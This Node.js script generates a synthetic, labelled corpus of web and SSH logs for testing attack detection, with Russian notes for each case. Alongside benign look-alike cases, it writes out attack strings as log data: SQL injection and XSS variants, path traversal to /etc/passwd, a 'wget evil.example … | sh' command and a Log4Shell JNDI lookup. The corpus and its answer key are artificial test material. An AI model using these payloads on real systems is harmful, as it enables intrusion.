'use strict';
const fs = require('fs');
const path = require('path');

function prng(seed) { return () => { seed |= 0; seed = (seed + 0x6D2B79F5) | 0; let t = Math.imul(seed ^ (seed >>> 15), 1 | seed); t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t; return ((t ^ (t >>> 14)) >>> 0) / 4294967296; }; }
const rnd = prng(20261203);
const pick = (a) => a[Math.floor(rnd() * a.length)];
const int = (a, b) => a + Math.floor(rnd() * (b - a + 1));

const DAY0 = Date.UTC(2026, 10, 20, 0, 0, 0);
const MON = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
const p2 = (n) => String(n).padStart(2, '0');
const webTime = (ms) => { const d = new Date(ms); return p2(d.getUTCDate()) + '/' + MON[d.getUTCMonth()] + '/' + d.getUTCFullYear() + ':' + p2(d.getUTCHours()) + ':' + p2(d.getUTCMinutes()) + ':' + p2(d.getUTCSeconds()) + ' +0300'; };
const sysTime = (ms) => { const d = new Date(ms); return MON[d.getUTCMonth()] + ' ' + String(d.getUTCDate()).padStart(2, ' ') + ' ' + p2(d.getUTCHours()) + ':' + p2(d.getUTCMinutes()) + ':' + p2(d.getUTCSeconds()); };

const web = [], ssh = [];
const UA_BROWSER = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36', 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1', 'Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0'];
const W = (t, ip, method, target, status, ua, size = int(300, 9000), ref = '-', user = '-') =>
  web.push([t, `${ip} - ${user} [${webTime(t)}] "${method} ${target} HTTP/1.1" ${status} ${size} "${ref}" "${ua}"`]);
const S_FAIL = (t, ip, user, invalid = false) => ssh.push([t, `${sysTime(t)} web sshd[${int(1000, 9999)}]: Failed password for ${invalid ? 'invalid user ' : ''}${user} from ${ip} port ${int(20000, 60000)} ssh2`]);
const S_OK = (t, ip, user) => ssh.push([t, `${sysTime(t)} web sshd[${int(1000, 9999)}]: Accepted password for ${user} from ${ip} port ${int(20000, 60000)} ssh2`]);
const S_NOISE = (t, ip, user) => ssh.push([t, `${sysTime(t)} web sshd[${int(1000, 9999)}]: Invalid user ${user} from ${ip} port ${int(20000, 60000)}`]);

const labels = [];
const benign = [];

const PAGES = ['/', '/news', '/news/1', '/news/2', '/about', '/contacts', '/shop', '/shop/item/12', '/shop/item/48', '/static/app.css', '/static/app.js', '/img/logo.png', '/blog', '/blog/post-7', '/login', '/cart'];
const normalIps = Array.from({ length: 300 }, () => `${int(80, 95)}.${int(1, 250)}.${int(1, 250)}.${int(1, 250)}`);
for (let i = 0; i < 20000; i++) {
  const t = DAY0 + Math.floor(rnd() * 86400000);
  const r = rnd();
  W(t, pick(normalIps), pick(['GET', 'GET', 'GET', 'POST']), r < 0.015 ? '/old-page-' + int(1, 50) : pick(PAGES), r < 0.015 ? 404 : r < 0.1 ? 304 : r < 0.13 ? 301 : 200, pick(UA_BROWSER));
}

{
  const ip = '66.249.66.1', ua = 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)';
  for (let i = 0; i < 3000; i++) W(DAY0 + Math.floor(rnd() * 86400000), ip, 'GET', pick(PAGES), 200, ua);
  for (let i = 0; i < 40; i++) W(DAY0 + 10 * 3600000 + i * 1200, ip, 'GET', '/removed/page-' + i, 404, ua);
  benign.push({ ip, why: 'поисковый бот, 40 ответов 404 за минуту' });
}
{
  const ip = '192.0.2.50';
  for (let i = 0; i < 400; i++) W(DAY0 + 9 * 3600000 + Math.floor(rnd() * 3600000), ip, 'GET', pick(PAGES), 200, pick(UA_BROWSER));
  const users = ['anna', 'boris', 'clara', 'dmitry', 'elena', 'fedor'];
  for (let i = 0; i < 12; i++) S_FAIL(DAY0 + 9 * 3600000 + 600000 + i * 4000, ip, pick(users));
  for (let i = 0; i < 20; i++) S_OK(DAY0 + 9 * 3600000 + 590000 + i * 7000, ip, users[i % users.length]);
  benign.push({ ip, why: 'общий адрес (NAT): 12 ошибок входа и 20 успешных входов разных людей' });
}
{ const ip = '198.51.100.77'; for (let i = 0; i < 3; i++) S_FAIL(DAY0 + 11 * 3600000 + i * 9000, ip, 'maria'); S_OK(DAY0 + 11 * 3600000 + 40000, ip, 'maria'); benign.push({ ip, why: 'человек 3 раза ошибся паролем и вошёл' }); }
{ const ip = '198.51.100.78'; W(DAY0 + 3600000, ip, 'GET', '/search?q=sql+union+select+tutorial', 200, UA_BROWSER[0]); W(DAY0 + 3700000, ip, 'GET', '/search?q=how+to+select+from+table', 200, UA_BROWSER[0]); benign.push({ ip, why: 'обычный поиск со словами про SQL' }); }
{ const ip = '198.51.100.79'; for (let i = 0; i < 12; i++) W(DAY0 + 14 * 3600000 + i * 50000, ip, 'GET', '/dead-link-' + i, 404, UA_BROWSER[1]); benign.push({ ip, why: 'человек кликает по 12 битым ссылкам за 10 минут' }); }
{ const ip = '10.0.0.5'; for (let i = 0; i < 2880; i++) W(DAY0 + i * 30000, ip, 'GET', '/health', 200, 'kube-probe/1.28', 15); benign.push({ ip, why: 'мониторинг, запрос раз в 30 секунд' }); }
{ const ip = '198.51.100.80'; for (let i = 0; i < 600; i++) W(DAY0 + 16 * 3600000 + i * 1000, ip, 'GET', pick(PAGES), 200, UA_BROWSER[2]); benign.push({ ip, why: 'активный пользователь: 60 страниц в минуту, все 200' }); }

{ const ip = '198.51.100.81'; const T = DAY0 + 12 * 3600000; [['GET', '/wp-login.php', 200], ['POST', '/wp-login.php', 302], ['GET', '/wp-admin/', 200], ['GET', '/wp-admin/admin-ajax.php', 200], ['GET', '/wp-admin/load-scripts.php', 200], ['GET', '/wp-admin/post.php', 200], ['GET', '/wp-admin/upload.php', 200]].forEach(([m, p, c], i) => W(T + i * 15000, ip, m, p, c, UA_BROWSER[0])); benign.push({ ip, why: 'владелец сайта работает в админке WordPress' }); }

const T0 = DAY0 + 2 * 3600000;
{ const ip = '45.155.1.10'; for (let i = 0; i < 150; i++) S_FAIL(T0 + i * 2000, ip, pick(['root', 'admin', 'ubuntu']), i % 3 === 0); labels.push({ ip, type: 'brute', note: 'перебор root/admin/ubuntu, 150 попыток за 5 минут' }); }
{ const ip = '45.155.1.11'; for (let i = 0; i < 60; i++) S_FAIL(T0 + 600000 + i * 1500, ip, 'deploy'); S_OK(T0 + 600000 + 61 * 1500, ip, 'deploy'); labels.push({ ip, type: 'brute', mustBeHigh: true, note: 'перебор и УСПЕШНЫЙ вход под deploy' }); }
{ const ip = '45.155.1.12'; const users = Array.from({ length: 20 }, (_, i) => 'user' + i); for (let r = 0; r < 2; r++) users.forEach((u, i) => S_FAIL(T0 + 1200000 + r * 45000 + i * 1500, ip, u, true)); labels.push({ ip, type: 'spray', note: 'распыление: 20 логинов по 2 попытки' }); }
{
  const ips = []; for (let i = 0; i < 40; i++) ips.push(`91.${int(100, 200)}.${int(1, 250)}.${int(1, 250)}`);
  ips.forEach((ip, i) => { for (let k = 0; k < 3; k++) S_FAIL(T0 + 1800000 + Math.floor(rnd() * 1200000), ip, 'root'); });
  labels.push({ ip: ips, type: 'dist', user: 'root', note: 'перебор root с 40 адресов, по 3 попытки' }); }
{ const ip = '45.155.1.14'; for (let i = 0; i < 40; i++) ssh.push([T0 + 1500000 + i * 1500, `${sysTime(T0 + 1500000 + i * 1500)} web sshd-session[${int(1000, 9999)}]: Failed password for invalid user ${pick(['pi', 'oracle', 'test'])} from ${ip} port ${int(20000, 60000)} ssh2`]); labels.push({ ip, type: 'brute', note: 'перебор в журнале нового формата (sshd-session), 40 попыток' }); }
{ const ip = '185.220.101.5'; for (let i = 0; i < 400; i++) W(T0 + 3000000 + i * 300, ip, 'GET', '/' + pick(['admin', 'test', 'old', 'backup', 'api', 'dev', 'x', 'files']) + int(1, 9999) + pick(['', '.php', '.html', '/']), 404, UA_BROWSER[0]); labels.push({ ip, type: 'scan', note: '400 запросов к несуществующим страницам за 2 минуты' }); }
{ const ip = '185.220.101.6'; ['/.env', '/.git/config', '/wp-login.php', '/phpmyadmin/', '/config.php', '/backup.zip'].forEach((p, i) => W(T0 + 3300000 + i * 40000, ip, 'GET', p, 404, UA_BROWSER[0])); labels.push({ ip, type: 'scan', note: 'медленная разведка: 6 секретных адресов за 4 минуты' }); }
{ const ip = '185.220.101.7'; W(T0 + 3500000, ip, 'GET', '/.env', 200, UA_BROWSER[0], 412); labels.push({ ip, type: 'exposure', note: '/.env отдан со статусом 200' }); }
{ const ip = '185.220.101.12'; for (let i = 0; i < 3; i++) W(T0 + 3600000 + i * 5000, ip, 'GET', '/?id=' + i, 200, 'sqlmap/1.7.2#stable (https://sqlmap.org)'); labels.push({ ip, type: 'scantool', note: 'программа sqlmap назвалась в User-Agent, всего 3 запроса' }); }
{ const ip = '185.220.101.13'; ['/.env', '/wp-login.php', '/.git/config', '/phpmyadmin/'].forEach((p, i) => W(T0 + 3700000 + i * 20000, ip, 'GET', p, 404, 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)')); labels.push({ ip, type: 'scan', note: 'назвался Googlebot, но ходит по секретным адресам' }); }
{ const ip = '193.32.1.8'; const P = ["/item?id=1' OR 1=1--", '/item?id=1%27%20OR%201%3D1--', '/item?id=1%2527%2520or%25201%253D1--', "/item?id=1' oR 1=1 --", '/item?id=1 union/**/select 1,2,3 from users', '/item?id=1%20UNION%20ALL%20SELECT%20NULL,NULL,NULL--', '/item?id=1 AND SLEEP(5)'];
  P.forEach((p, i) => W(T0 + 4000000 + i * 8000, ip, 'GET', p, [200, 403, 403, 500, 403, 403, 200][i], UA_BROWSER[0])); labels.push({ ip, type: 'sqli', note: '7 вариантов SQL-инъекции (простые, закодированные, двойное кодирование, регистр, комментарии)' }); }
{ const ip = '193.32.1.9'; ['/download?file=../../../../etc/passwd', '/download?file=..%2f..%2f..%2fetc%2fpasswd', '/download?file=....//....//etc/passwd', '/download?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fwindows%2fwin.ini'].forEach((p, i) => W(T0 + 4200000 + i * 7000, ip, 'GET', p, 404, UA_BROWSER[1])); labels.push({ ip, type: 'traversal', note: '4 варианта обхода путей' }); }
{ const ip = '193.32.1.10'; ['/search?q=<script>alert(1)</script>', '/search?q=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E', '/search?q=<img src=x onerror=alert(1)>'].forEach((p, i) => W(T0 + 4400000 + i * 7000, ip, 'GET', p, 200, UA_BROWSER[2])); labels.push({ ip, type: 'xss', note: '3 варианта XSS' }); }
{ const ip = '193.32.1.11'; W(T0 + 4600000, ip, 'GET', '/index.php?cmd=wget%20http://evil.example/s.sh%7Csh', 404, UA_BROWSER[0]); W(T0 + 4610000, ip, 'GET', '/', 200, '${jndi:ldap://203.0.113.9/a}'); W(T0 + 4620000, ip, 'GET', '/run?x=1;cat%20/etc/passwd', 500, UA_BROWSER[0]); labels.push({ ip, type: 'rce', note: 'команды в адресе и Log4Shell в User-Agent' }); }

const dir = path.join(__dirname, 'corpus');
fs.mkdirSync(dir, { recursive: true });
const byTime = (a, b) => a[0] - b[0];
fs.writeFileSync(path.join(dir, 'access.log'), web.sort(byTime).map((x) => x[1]).join('\n') + '\n');

const sshAll = ssh.slice();
for (let i = 0; i < 200; i++) { const t = DAY0 + Math.floor(rnd() * 86400000); sshAll.push([t, `${sysTime(t)} web CRON[${int(100, 999)}]: pam_unix(cron:session): session opened for user root`]); }
fs.writeFileSync(path.join(dir, 'auth.log'), sshAll.sort(byTime).map((x) => x[1]).join('\n') + '\n');
fs.writeFileSync(path.join(dir, 'labels.json'), JSON.stringify({ attacks: labels, benign }, null, 1));
console.log('Корпус создан: access.log ' + web.length + ' строк, auth.log ' + sshAll.length + ' строк, атак ' + labels.length + ', безобидных случаев ' + benign.length);
